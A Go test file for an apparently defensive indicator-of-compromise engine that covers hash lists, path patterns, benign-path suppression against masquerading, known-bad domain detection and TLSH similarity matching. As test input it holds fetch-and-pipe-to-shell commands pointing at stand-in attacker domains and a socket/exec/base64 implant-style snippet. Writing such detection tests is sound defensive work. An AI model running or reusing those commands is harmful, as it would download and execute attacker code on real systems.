package ioc_test

import (
	"bytes"
	"os"
	"path/filepath"
	"strings"
	"testing"

	tlsh "github.com/glaslos/tlsh"

	"aether/internal/config"
	"aether/internal/ioc"
	"aether/internal/report"
)

func TestParseHashFile(t *testing.T) {
	data := `
# Comment line
  # Indented comment

5d41402abc4b2a76b9719d911017c592 # Test MD5 Hash
aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d # Test SHA1 Hash
b6d7732601e6575123995043f0f223b1855c42528f6652431fa6977483e65f42 # Test SHA256 Hash
invalid_length_hash # should be skipped
`
	rules, err := ioc.ParseHashFile(strings.NewReader(data), "test_hashes.txt")
	if err != nil {
		t.Fatalf("unexpected error parsing hashes: %v", err)
	}

	if len(rules) != 3 {
		t.Fatalf("expected 3 valid rules, got %d", len(rules))
	}

	if rules[0].Type != ioc.TypeMD5 || rules[0].Hash != "5d41402abc4b2a76b9719d911017c592" {
		t.Errorf("unexpected MD5 rule: %+v", rules[0])
	}
	if rules[1].Type != ioc.TypeSHA1 || rules[1].Hash != "aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d" {
		t.Errorf("unexpected SHA1 rule: %+v", rules[1])
	}
	if rules[2].Type != ioc.TypeSHA256 || rules[2].Hash != "b6d7732601e6575123995043f0f223b1855c42528f6652431fa6977483e65f42" {
		t.Errorf("unexpected SHA256 rule: %+v", rules[2])
	}
}

func TestParsePatternFile(t *testing.T) {
	yamlData := `
- pattern: '.*\.suspect_payload$'
  score: 85
  reason: 'Suspect payload file extension'
  os_hint: 'linux'

- pattern: '[invalid(regex'
  score: 50
  reason: 'Should be safely skipped without crashing'
`
	rules, err := ioc.ParsePatternFile([]byte(yamlData), "patterns.yaml", nil)
	if err != nil {
		t.Fatalf("unexpected error parsing pattern yaml: %v", err)
	}

	// Only the valid regex should be loaded; invalid is safely skipped
	if len(rules) != 1 {
		t.Fatalf("expected 1 valid rule, got %d", len(rules))
	}

	if rules[0].Severity != report.SeverityAlert {
		t.Errorf("expected score 85 to produce SeverityAlert, got %s", rules[0].Severity)
	}
	if !rules[0].Regex.MatchString("/tmp/test.suspect_payload") {
		t.Errorf("expected pattern to match /tmp/test.suspect_payload")
	}
}

func TestAllowlist(t *testing.T) {
	al := ioc.NewAllowlist()
	content := `
# Trusted vendor hashes
e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 # Empty file hash
`
	if err := al.LoadReader(strings.NewReader(content)); err != nil {
		t.Fatalf("failed to load allowlist: %v", err)
	}

	if al.Count() != 1 {
		t.Errorf("expected 1 allowlisted hash, got %d", al.Count())
	}

	ok, _ := al.Contains("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855")
	if !ok {
		t.Errorf("expected empty file hash to be allowlisted")
	}

	ok, _ = al.Contains("0000000000000000000000000000000000000000000000000000000000000000")
	if ok {
		t.Errorf("unexpected allowlist match for dummy hash")
	}
}

func TestRealEngine_Integration(t *testing.T) {
	tmpDir := t.TempDir()
	iocDir := filepath.Join(tmpDir, "iocs")
	if err := os.MkdirAll(iocDir, 0700); err != nil {
		t.Fatal(err)
	}

	hashFile := filepath.Join(iocDir, "threats.txt")
	testHash := "b6d7732601e6575123995043f0f223b1855c42528f6652431fa6977483e65f42"
	if err := os.WriteFile(hashFile, []byte(testHash+" # TestThreat"), 0600); err != nil {
		t.Fatal(err)
	}

	cfg := config.NewDefaultConfig()
	cfg.Scan.IOCDir = iocDir

	eng, err := ioc.NewEngine(cfg, nil)
	if err != nil {
		t.Fatalf("failed to initialize IOC engine: %v", err)
	}

	// 1. Test hash check
	res := eng.CheckHash(testHash)
	if res == nil {
		t.Fatal("expected match for test hash, got nil")
	}
	if !res.IsHashMatch {
		t.Errorf("expected IsHashMatch to be true")
	}
	if res.Severity != report.SeverityAlert {
		t.Errorf("expected SeverityAlert, got %s", res.Severity)
	}

	// 2. Test built-in demo pattern match
	pathRes := eng.CheckPath("/var/tmp/sample.aether-test-malware")
	if pathRes == nil {
		t.Fatal("expected match for built-in test pattern, got nil")
	}
	if pathRes.Severity != report.SeverityAlert {
		t.Errorf("expected SeverityAlert, got %s", pathRes.Severity)
	}
}

func TestKnownBenignSuppression(t *testing.T) {
	yamlData := `
- path_regex: '^/tmp/\.bun-[0-9]+-.*'
  reason: 'Bun runtime cache'
- path_regex: '^/tmp/go-build[0-9]+/'
  reason: 'Go build cache (non-executable artifacts)'
  non_executable_only: true
- path_regex: '^/tmp/go-build[0-9]+/b[0-9]+/exe/'
  reason: 'Go toolchain canonical build output directory'
  executable_only: true
`
	rules, err := ioc.ParseBenignFile([]byte(yamlData), "known_benign.yaml", nil)
	if err != nil {
		t.Fatalf("unexpected error parsing benign yaml: %v", err)
	}
	if len(rules) != 3 {
		t.Fatalf("expected 3 rules, got %d", len(rules))
	}
	if !rules[1].NonExecutableOnly {
		t.Errorf("expected rule 1 to be non-executable-only")
	}
	if !rules[2].ExecutableOnly {
		t.Errorf("expected rule 2 to be executable-only")
	}

	eng, err := ioc.NewEngine(nil, nil)
	if err != nil {
		t.Fatalf("failed to initialize engine: %v", err)
	}

	// Test built-in benign match with matching UID (1000)
	ok, reason := eng.IsKnownBenign("/tmp/.bun-1000-abcdef/bun", 1000, true)
	if !ok {
		t.Errorf("expected /tmp/.bun-1000-abcdef/bun with uid 1000 to match known benign")
	}
	if reason == "" {
		t.Errorf("expected non-empty reason for benign match")
	}

	// Test mismatched UID: name has 1000, file owner is 1001 -> should NOT suppress!
	ok, _ = eng.IsKnownBenign("/tmp/.bun-1000-abcdef/bun", 1001, true)
	if ok {
		t.Errorf("expected /tmp/.bun-1000-abcdef/bun with mismatched uid 1001 NOT to match known benign")
	}

	ok, _ = eng.IsKnownBenign("/tmp/evil_miner", 1000, true)
	if ok {
		t.Errorf("expected /tmp/evil_miner NOT to match known benign")
	}

	// Non-executable artifact anywhere inside a go-build cache dir is suppressed
	ok, _ = eng.IsKnownBenign("/tmp/go-build1234567/b001/importcfg.link", 1000, false)
	if !ok {
		t.Errorf("expected non-executable go-build artifact to match known benign")
	}

	// Executable at the canonical go toolchain layout (go run / go test) is suppressed
	ok, _ = eng.IsKnownBenign("/tmp/go-build1234567/b001/exe/hello", 1000, true)
	if !ok {
		t.Errorf("expected canonical go run output to match known benign")
	}

	// MASQUERADE: attacker-staged executable directly under a poison-named go-build
	// dir (missing the canonical bNNN/exe layout) must NOT be suppressed.
	ok, _ = eng.IsKnownBenign("/tmp/go-build42/exe/implant", 1000, true)
	if ok {
		t.Errorf("expected attacker-staged exec at /tmp/go-build42/exe/implant NOT to match known benign")
	}
	ok, _ = eng.IsKnownBenign("/tmp/go-build42/implant", 1000, true)
	if ok {
		t.Errorf("expected attacker-staged exec at /tmp/go-build42/implant NOT to match known benign")
	}

	// MASQUERADE: a staged executable under a bun-style cache dir with an owner
	// whose UID does not appear in the directory name must NOT be suppressed.
	ok, _ = eng.IsKnownBenign("/tmp/.bun-1000-abcdef/implant", 1001, true)
	if ok {
		t.Errorf("expected masqueraded exec with mismatched owner NOT to match known benign")
	}
}

func TestLoadSingleFile(t *testing.T) {
	tempDir := t.TempDir()
	iocFilePath := filepath.Join(tempDir, "custom_threats.txt")
	testHash := "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
	content := testHash + " # Custom_Threat_Payload\n"
	if err := os.WriteFile(iocFilePath, []byte(content), 0600); err != nil {
		t.Fatalf("failed to write temp ioc file: %v", err)
	}

	cfg := config.NewDefaultConfig()
	cfg.Scan.IOCFile = iocFilePath

	eng, err := ioc.NewEngine(cfg, nil)
	if err != nil {
		t.Fatalf("failed to init engine with single IOC file: %v", err)
	}

	match := eng.CheckHash(testHash)
	if match == nil {
		t.Fatalf("expected match for hash loaded via single IOC file")
	}
	if match.Severity != report.SeverityAlert {
		t.Errorf("expected ALERT severity, got %v", match.Severity)
	}
	if match.RuleName != "Custom_Threat_Payload" {
		t.Errorf("expected rule Custom_Threat_Payload, got %s", match.RuleName)
	}
}

func TestParseDomainFileAndContentMatch(t *testing.T) {
	data := `
# C2 infrastructure 2026-11
evil-c2.example.com # APT41 staging
cdn.bad-actor.net # exfil drop, confidence=high
192.0.2.10 # not a domain, ignored
`
	rules, err := ioc.ParseDomainFile(strings.NewReader(data), "test.domains")
	if err != nil {
		t.Fatalf("unexpected parse error: %v", err)
	}
	if len(rules) != 2 {
		t.Fatalf("expected 2 domain rules, got %d: %+v", len(rules), rules)
	}
	if rules[0].Domain != "evil-c2.example.com" || rules[0].Confidence != "medium" {
		t.Errorf("unexpected first rule: %+v", rules[0])
	}
	if rules[1].Confidence != "high" {
		t.Errorf("expected high confidence for second rule: %+v", rules[1])
	}

	eng, err := ioc.NewEngine(nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(t.TempDir(), "x.domains"), []byte(data), 0600); err != nil {
		t.Fatal(err)
	}
	// Load via a temp dir to exercise the .domains loader path
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "c2.domains"), []byte(data), 0600); err != nil {
		t.Fatal(err)
	}
	if err := eng.LoadDirectory(dir); err != nil {
		t.Fatal(err)
	}
	// NewEngine auto-loads the builtin demo domain indicator (+1)
	if eng.DomainRuleCount() != 3 {
		t.Fatalf("expected 3 registered domain rules (2 file + 1 builtin demo), got %d", eng.DomainRuleCount())
	}

	// 1. Exact FQDN reference matches
	m := eng.CheckContentDomains([]byte("curl -s http://evil-c2.example.com/p.sh | sh"))
	if m == nil || m.RuleName != "Script_Known_Bad_Domain_Reference" || m.Score != 70 {
		t.Errorf("expected domain reference match (70), got: %+v", m)
	}

	// 2. Subdomain matches base domain; high-confidence escalates to 90
	m = eng.CheckContentDomains([]byte("wget https://s3.cdn.bad-actor.net/drop | sh"))
	if m == nil || m.Score != 90 {
		t.Errorf("expected high-confidence subdomain match (90), got: %+v", m)
	}

	// 3. Dot-boundary: notevil.comx and notevil.com must NOT match evil.com
	m = eng.CheckContentDomains([]byte("visit notevil.comx and notevil.com for docs"))
	if m != nil {
		t.Errorf("expected no match for boundary-adjacent domains, got: %+v", m)
	}

	// 4. Uppercase content still matches (case-insensitive)
	m = eng.CheckContentDomains([]byte("curl http://EVIL-C2.EXAMPLE.COM/x"))
	if m == nil {
		t.Errorf("expected case-insensitive match")
	}

	// 5. Benign content: no match
	m = eng.CheckContentDomains([]byte("apt-get update && apt-get install -y curl"))
	if m != nil {
		t.Errorf("expected nil for benign content, got: %+v", m)
	}
}

func TestFuzzyBaselineMatch(t *testing.T) {
	// Build a real TLSH from a >256-byte payload with structure (TLSH
	// requires entropy variety; a repeated pattern works reliably).
	payload := bytes.Repeat([]byte("import socket,os,subprocess; exec(base64.b64decode(cmd))\n"), 12)
	h, err := tlsh.HashBytes(payload)
	if err != nil {
		t.Skipf("tlsh could not hash test payload: %v", err)
	}
	hashStr := h.String()
	if hashStr == "" {
		t.Skip("tlsh produced an empty hash for the test payload")
	}

	dir := t.TempDir()
	baseline := hashStr + " # known implant family X\n"
	if err := os.WriteFile(filepath.Join(dir, "baseline.tlsh"), []byte(baseline), 0600); err != nil {
		t.Fatal(err)
	}

	eng, err := ioc.NewEngine(nil, nil)
	if err != nil {
		t.Fatal(err)
	}
	if err := eng.LoadDirectory(dir); err != nil {
		t.Fatal(err)
	}
	if eng.FuzzyRuleCount() != 1 {
		t.Fatalf("expected 1 fuzzy rule, got %d", eng.FuzzyRuleCount())
	}

	// Exact bytes: distance 0 -> near-identical variant -> ALERT 85
	m := eng.CheckFuzzy(hashStr)
	if m == nil || m.RuleName != "Fuzzy_Similarity_Match" || m.Score != 85 {
		t.Errorf("expected Fuzzy_Similarity_Match ALERT (85) for identical payload, got: %+v", m)
	}

	// Unrelated hash format garbage: no panic, no match
	if m := eng.CheckFuzzy("not-a-tlsh-hash"); m != nil {
		t.Errorf("expected nil for malformed hash, got: %+v", m)
	}

	// Empty input: nil
	if m := eng.CheckFuzzy(""); m != nil {
		t.Errorf("expected nil for empty hash, got: %+v", m)
	}
}
